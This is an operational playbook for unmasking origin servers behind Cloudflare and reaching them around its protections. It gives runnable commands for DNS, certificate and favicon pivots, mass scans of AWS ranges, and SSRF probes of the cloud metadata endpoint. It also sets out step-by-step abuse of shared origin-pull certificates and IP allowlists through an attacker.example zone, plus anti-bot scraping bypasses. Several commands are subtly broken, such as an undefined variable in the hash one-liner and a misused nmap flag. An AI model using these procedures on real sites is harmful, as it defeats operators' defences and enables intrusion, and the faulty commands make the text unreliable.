# Uncovering Cloudflare Origins

Operational playbook for locating and validating the real origin server behind Cloudflare, and for abusing Cloudflare-controlled trust relationships to reach it.

## Passive DNS and certificate history mining

**When to use:** First pass against any Cloudflare-fronted domain; fastest way to surface a stale A record or a SAN that still resolves to the origin.

1. Query historical DNS record providers for the target domain; look for A/AAAA records that predate Cloudflare enrollment or that resolve outside Cloudflare anycast ranges.
2. Pull historical certificates (CT logs / passive SSL databases); extract every hostname and any IP appearing in SAN fields.
3. For each candidate hostname, resolve it now and record whether it is DNS-only.

```
# passive DNS lookups (example sources, many offer free tiers)
curl -s "https://api.hackertarget.com/hostsearch/?q=target.com"
curl -s "https://crt.sh/?q=%25.target.com&output=json" | jq -r '.[].name_value' | sort -u
```

4. Treat any candidate IP as unverified until it passes the validation procedure below.

## DNS-only sibling enumeration

**When to use:** The target's A record is proxied, but the zone still exports records Cloudflare does not proxy.

1. Enumerate all records in the zone and split them into proxied vs DNS-only.
2. Priority names to check first: `direct`, `origin`, `api`, `admin`, `cpanel`, `autodiscover`, `mail`, `mx`, `staging`, plus forgotten IPv6-only hostnames.
3. Look for any DNS-only A/AAAA/CNAME that resolves to a hosting provider range rather than Cloudflare ranges.
4. A single unproxied record is sufficient to leak the box — check the boring names before running paid tools.

```
dig +short target.com A
dig +short target.com AAAA
dig +short direct.target.com A
dig +short origin.target.com A
dig +short mail.target.com A
dig +short MX target.com
```

## Mail infrastructure pivot

**When to use:** Web and mail appear to share a host, or mail bounces leak internal addressing.

1. Audit DNS-only TXT/SPF records, MX records, and the mail providers in use.
2. Read SPF `include:` chains and SPF `ip4:`/`ip6:` entries — operators often publish the origin IP range there.
3. Send mail to a non-existent user and read the bounce; many MTAs leak the sending host IP in `Received:` headers.
4. Capture SMTP banners and compare the host header to known web hosts.
5. Check web-side `Received:` headers on any error page, PDF, or email-bounced page for the internal IP.

```
dig +short target.com TXT
dig +short MX target.com
host -t MX target.com
```

## Search-engine and index pivots

**When to use:** The origin serves the same content but is indexed under an IP URL.

1. Extract a unique string from the target homepage (rare CSS class, unique JS filename, distinctive error text, custom header value).
2. Search Shodan, Censys, Google, and other indexes for that string; operators frequently index the origin by IP.
3. Repeat with the target's `favicon.ico` by hash — favicon matching surfaces the origin even when body content differs.

```
# favicon-hash pivots
python3 CloudFlare-IP.py -target target.com
python3 fav-up -url https://target.com -output fav_hashes.txt

# shodan content search (needs API key)
curl -s "https://api.shodan.io/shodan/host/search?key=$SHODAN_KEY&query=http.title:%22Unique+Title%22" | jq .
```

## Favicon hashing

**When to use:** The origin responds with the same favicon but a different body, title, or banner.

1. Download the favicon from the proxied site and compute its hash.
2. Search Shodan/Censys/FOFA for the hash (`http.favicon.hash:<hash>`).
3. Extract the IP from the results and validate it with the Host-header procedure below.

```
curl -sk https://target.com/favicon.ico -o /tmp/fav.ico
python3 -c "import mmh3,hashlib;print(mmh3.hash(icon))"
shodan search "http.favicon.hash:<HASH>"
```

## Certificate SAN extraction

**When to use:** CT logs contain SANs that point directly at an origin IP or an unproxied hostname.

1. Pull certificates from CT for the domain and any related names.
2. Extract IP SANs — an IP in a SAN is often the origin.
3. Resolve each SAN and compare against Cloudflare anycast ranges.

```
crtsh:
curl -s "https://crt.sh/?q=%25.target.com&output=json" \
  | jq -r '.[] | .name_value' | tr '\n' '\n' | grep -E '^[0-9]+\.' | sort -u
```

## Cloudflare IP range filtering

**When to use:** You have a candidate IP list and need to drop Cloudflare egress nodes.

1. Download the published Cloudflare IPv4/IPv6 ranges.
2. Remove any candidate that falls inside them (those are the proxy, not the origin).
3. Remaining IPs are candidate origins — validate each.

```
curl -s https://www.cloudflare.com/ips-v4
curl -s https://www.cloudflare.com/ips-v6
```

## Automated origin-discovery tooling

**When to use:** Manual pivots stall; you want automated multi-source collection with response matching.

| Tool | Source | Notes |
|---|---|---|
| CF-Hero | current DNS, historical DNS, Shodan, Censys, ZoomEye, SecurityTrails | Validates candidates by response matching to cut false positives; API keys in `~/.config/cf-hero.yaml` |
| CloudFlair | Censys certificate search | Extracts candidate IPv4 hosts and diffs responses. Note: as of late 2024 free Censys accounts no longer expose the API access CloudFlair expected |
| CloakQuest3r | Python | Purpose-built origin IP discovery for Cloudflare and similar reverse proxies |
| hakoriginfinder | Shodan-based | Takes a candidate IP set and searches for the site content across the same netblock |
| CloudPeler | crimeflare API | Wrapper over the CrimeFlare database |
| crimeflare.org / crimeflare.herokuapp.com | web UI | Search the domain directly in the Cloudflare bypass database |
| leaked.site | resolver/cloudflare.0 | Cloudflare-resolver leak lookup |

```
# CF-Hero with extra data sources enabled
# API keys are configured in ~/.config/cf-hero.yaml
go install -v github.com/musana/cf-hero/cmd/cf-hero@latest
cf-hero -f domains.txt -shodan -censys -securitytrails -title "Target title"
```

```
# hakoriginfinder: search the origin's netblock for the same content
python3 hakoriginfinder.py -u https://target.com -m 20
```

```
# CrimeFlare / CloudPeler direct lookups
curl -s "https://crt.sh/?q=target.com&output=json" -o /tmp/ct.json
python3 cloudpeler.py -d target.com
```

## Cloudflare-resolver leaks

**When to use:** The site resolves through a Cloudflare-nameserver resolver whose internal resolver IP may also serve the origin content.

1. Determine the authoritative NS and the resolver IPs in use.
2. Check the leaked.site resolver listing for Cloudflare resolver IPs.
3. Request those IPs directly with the target `Host` header — they sometimes front the origin.

```
curl -s "https://leaked.site/index.php?resolver/cloudflare.0/" | grep -oE '[0-9]{1,3}(\.[0-9]{1,3}){3}' | sort -u
```

## Candidate origin validation

**When to use:** Mandatory after every discovery method — before reporting or attacking any candidate IP.

1. Send the real hostname as both SNI and `Host` so the origin vhost answers.
2. Record status code, page title, favicon hash, body hash, response headers, and error-page content.
3. A true origin response normally lacks Cloudflare artifacts: `cf-ray`, `cf-cache-status`, `cf-mitigated`, `/cdn-cgi/trace`.
4. Compare the TLS certificate SANs and web server banner against the proxied site; discard shared-hosting false positives.
5. Optionally compare JA3/JARM-style TLS fingerprints.
6. Prefer an origin hit that matches on body hash + favicon hash + certificate, not just status code.

```
TARGET=target.com
IP=1.2.3.4

# Send the real hostname in SNI + Host and inspect headers/body
curl -sk --resolve ${TARGET}:443:${IP} https://${TARGET}/ -D - -o /tmp/${TARGET}.body
```

```
# Compare the certificate directly exposed by the candidate IP
openssl s_client -connect ${IP}:443 -servername ${TARGET}
```

```
# Confirm the Cloudflare trace endpoint is absent on the origin
curl -sk --resolve ${TARGET}:443:${IP} https://${TARGET}/cdn-cgi/trace -D -
```

```
# Fingerprint the origin's TLS and HTTP stack
nmap -p 80,443 --script ssl-cert,http-title,http-favicon -h ${IP} -oN /tmp/${TARGET}.nmap
```

```
# Body/favicon hash comparison, proxied vs candidate
curl -sk https://${TARGET}/ -o /tmp/proxied.body; sha256sum /tmp/proxied.body
curl -sk --resolve ${TARGET}:443:${IP} https://${TARGET}/ -o /tmp/origin.body; sha256sum /tmp/origin.body
curl -sk https://${TARGET}/favicon.ico -o /tmp/proxied.ico; md5sum /tmp/proxied.ico
curl -sk --resolve ${TARGET}:443:${IP} https://${TARGET}/favicon.ico -o /tmp/origin.ico; md5sum /tmp/origin.ico
```

## Cloud provider range scanning

**When to use:** The origin is very likely inside a cloud provider; you have the provider's published range set and want to sweep it for the matching vhost.

1. Pull the provider IP range list and extract the relevant service prefix (example: EC2).
2. Masscan the ranges on 80/443.
3. Format the open ports into a host list and run `httpx` to fingerprint live web servers.
4. Re-check survivors with the target `Host` header and compare content.

```
# Find open ports
sudo masscan --max-rate 10000 -p80,443 $(curl -s https://ip-ranges.amazonaws.com/ip-ranges.json | jq -r '.prefixes[] | select(.service=="EC2") | .ip_prefix' | tr '\n' ' ') | grep "open" > all_open.txt
# Format results
cat all_open.txt | sed 's,.*port \(.*\)/tcp on \(.*\),\2:\1,' | tr -d " " > all_open_formated.txt
# Search actual web pages
httpx -silent -threads 200 -l all_open_formated.txt -random-agent -follow-redirects -json -no-color -o webs.json
```

```
# Filter to successful responses with a usable status chain
cat webs.json | jq -r "select((.failed==false) and (.chain_status_codes | length) > 0) | .url" > aws_webs.json
```

```
# Search via Host header
httpx -json -no-color -list aws_webs.json -header Host: target.com -threads 250 -random-agent -follow-redirects -o web_checks.json
```

## SSRF-driven origin discovery

**When to use:** The application has an SSRF primitive and the target uses a hostname Cloudflare cannot proxy.

1. Point the SSRF at the target's hostname, or at an internal-only hostname the app resolves.
2. Read the returned response body — some backends echo the resolved IP in headers or errors.
3. Use the SSRF to reach internal services on the same host that expose metadata or the vhost config.
4. If SSRF is blocked, use a redirector to reach otherwise-filtered internal destinations.

```
# typical SSRF probe shapes (adjust to the app's parameter)
curl -sk "https://target.com/?url=http://target.com/" -D -
curl -sk "https://target.com/?url=http://169.254.169.254/latest/meta-data/" -D -
```

## Cloudflare-managed alternate hostnames

**When to use:** No origin IP appears, but Cloudflare-owned hostnames are referenced by the app; these often bypass hostname-scoped WAF/Access/rate-limit rules.

1. Mine JS bundles, source maps, CSP headers, CI logs, screenshots, and public repos for `*.workers.dev`, `*.workers.dev` preview names, and `*.pages.dev`.
2. Request the alternate hostname directly and compare behavior with the vanity domain: status, headers, auth challenge, rate-limit response, caching.
3. Expect no origin IP from this path — the goal is policy divergence, not origin exposure.

```
curl -sk -D - https://app.workers.dev/ -o /tmp/alt.body
curl -sk -D - https://app.pages.dev/ -o /tmp/pages.body
```

## Authenticated Origin Pulls (AOP) abuse

**When to use:** The origin authenticates Cloudflare edge traffic with mTLS and (common misconfiguration) trusts the *global* Cloudflare AOP certificate.

1. Confirm AOP is enabled and determine scope: global, zone-level, or per-hostname.
2. Key fact: global AOP uses a Cloudflare-provided certificate shared across all Cloudflare accounts — it proves only "traffic came from the Cloudflare network," not "traffic came from this victim's zone."
3. If the origin trusts the global/shared AOP certificate, register your own domain in Cloudflare.
4. Point your domain's DNS at the victim's origin IP and proxy it (orange cloud).
5. Send traffic through your own zone with the victim's `Host`/hostname so the origin serves the victim's vhost from a valid Cloudflare source IP.
6. Compare protections: hostname-specific WAF, bot management, rate limiting, and Access policies tuned for the vanity domain no longer apply.

**Preconditions:** the origin must trust the shared/global AOP cert (not a zone-specific one), and you need the origin IP plus a Cloudflare account.

```
# Attacker-controlled zone pointed at the victim origin
# zone A: attacker.example  A  <victim origin IP>, proxied (orange cloud)
curl -sk https://attacker.example/ -H "Host: target.com" -D -
```

## Cloudflare IP allowlisting abuse

**When to use:** The origin firewall accepts only Cloudflare source ranges — but does not check which tenant.

1. Find the origin IP (previous techniques), then confirm allowlisting: a request from outside Cloudflare ranges should be dropped, one from your own Cloudflare tenant should pass.
2. Set up your own Cloudflare zone with an A record pointing at the victim origin IP.
3. Send requests through your zone so they egress from valid Cloudflare IPs.
4. Result: origin reachability without Cloudflare's per-zone protections, and often without the victim's WAF rules.

**Preconditions:** origin firewall trusts Cloudflare ranges broadly (not Cloudflare + authenticated tenant), and origin IP is known.

```
# Direct from your host (expected: refused/timeout)
curl -sk --connect-timeout 5 https://<ORIGIN_IP>/ -H "Host: target.com" -D -

# Through your own Cloudflare zone (expected: 200 with origin content)
curl -sk https://attacker.example/ -H "Host: target.com" -D -
```

## Originless and tunnel deployments

**When to use:** Suspect Cloudflare Tunnel or Workers/Pages acting as the origin.

1. Check for tunnel indicators: `cf-ray` on the origin-less host, absence of an origin cert, `cloudflared` connector behavior, or a self-hosted tunnel on the candidate IP.
2. If the deployment is originless, origin-IP hunting is a dead end — pivot to alternate hostnames, application-layer bugs, exposed cloud storage buckets, or the tunnel's own config/host.
3. Do not waste time on passive DNS in this case.

```
# Probe for a self-hosted tunnel endpoint on a candidate IP
curl -sk --resolve target.com:443:<IP> https://target.com/ -D - -o /dev/null
```

## Bypassing Cloudflare for scraping

**When to use:** You need page content at volume and the challenge/interstitial blocks automation.

1. Try cached copies first — cheapest and fastest.
2. Use a dedicated solver service for the JS/managed challenge.
3. Use a stealth-configured headless browser for interactive challenges.
4. Use a residential/smart proxy provider with built-in bypass as a fallback.
5. Only reverse-engineer the anti-bot logic when volume justifies the maintenance cost.

| Approach | Tools | Notes |
|---|---|---|
| Cache | Google cache, Internet Archive | No traffic to the origin; may be stale |
| Solvers | FlareSolverr, cloudscraper, cloudflare-scrape, CloudflareSolverRe, Cloudflare-IUAM-Solver, cloudflare-bypass (archived) | Run solvers locally or self-hosted to avoid sending challenge tokens to third parties |
| Headless browsers | Puppeteer + puppeteer-extra-plugin-stealth, Playwright (stealth support), SeleniumBase (UC Mode / CDP Mode) | SeleniumBase CDP Mode solves CAPTCHAs via DevTools Protocol |
| Smart proxies | ScraperAPI, Scrapingbee, Oxylabs, Smartproxy, ScrapeOps Proxy Aggregator (20+ providers behind one API) | Residential/ISP egress, continuous bypass maintenance |
| Custom scripts | CloudflareBypassForScraping | Adjustable request replay with fingerprint shaping |

```
# Cached copies
curl -s "https://webcache.googleusercontent.com/search?q=cache:https://www.petsathome.com/shop/en/pets/dog" | head -50
curl -s "http://archive.org/wayback/available?url=target.com"
```

```
# Local FlareSolverr
docker run -p 8191:8191 ghcr.io/flaresolverr/flaresolverr:latest
curl -s http://localhost:8191/v1 \
  -H "Content-Type: application/json" \
  -d '{"cmd":"request.get","url":"https://target.com","maxTimeout":60000}' | jq .solution.response
```

```
# SeleniumBase in stealth/UC mode
pip install seleniumbase
python3 - <<'PY'
from seleniumbase import Driver
with Driver(uc=True, headless=True) as d:
    d.get("https://target.com")
    print(d.get_page_source()[:2000])
PY
```

## Local tooling notes

- **Preconditions for the full toolchain:** `go` for CF-Hero; `masscan` requires `sudo`; `jq`; API keys for Shodan, Censys, ZoomEye, SecurityTrails in `~/.config/cf-hero.yaml`.
- **Preconditions for scraping bypass:** Docker for FlareSolverr; a Chromium build for SeleniumBase/Puppeteer/Playwright; a paid plan for commercial proxy providers.
- **Preconditions for AOP/allowlist abuse:** a Cloudflare account of your own and the victim's origin IP.
- **Preconditions for the Cloudflare range scan:** an explicit authorization scope covering the cloud provider ranges you masscan — sweeping a full provider range set is outside a typical single-target engagement.

## Reporting checklist

| Field | Content |
|---|---|
| Origin IP | Validated IP + validation evidence (body hash, favicon hash, cert SAN) |
| Cloudflare artifacts absent | `cf-ray`, `cf-cache-status`, `/cdn-cgi/trace` missing on origin response |
| Access path | Direct IP, AOP abuse, allowlist abuse, alternate hostname, or SSRF |
| Reachable bypasses | Which protections disappeared (WAF, bot management, rate limit, Access) |
| Negative results | Cache, Workers/Pages, mail pivot — record what ruled out |
| Caveats | Cloudflare Tunnel / originless deployment, shared-hosting false positives |
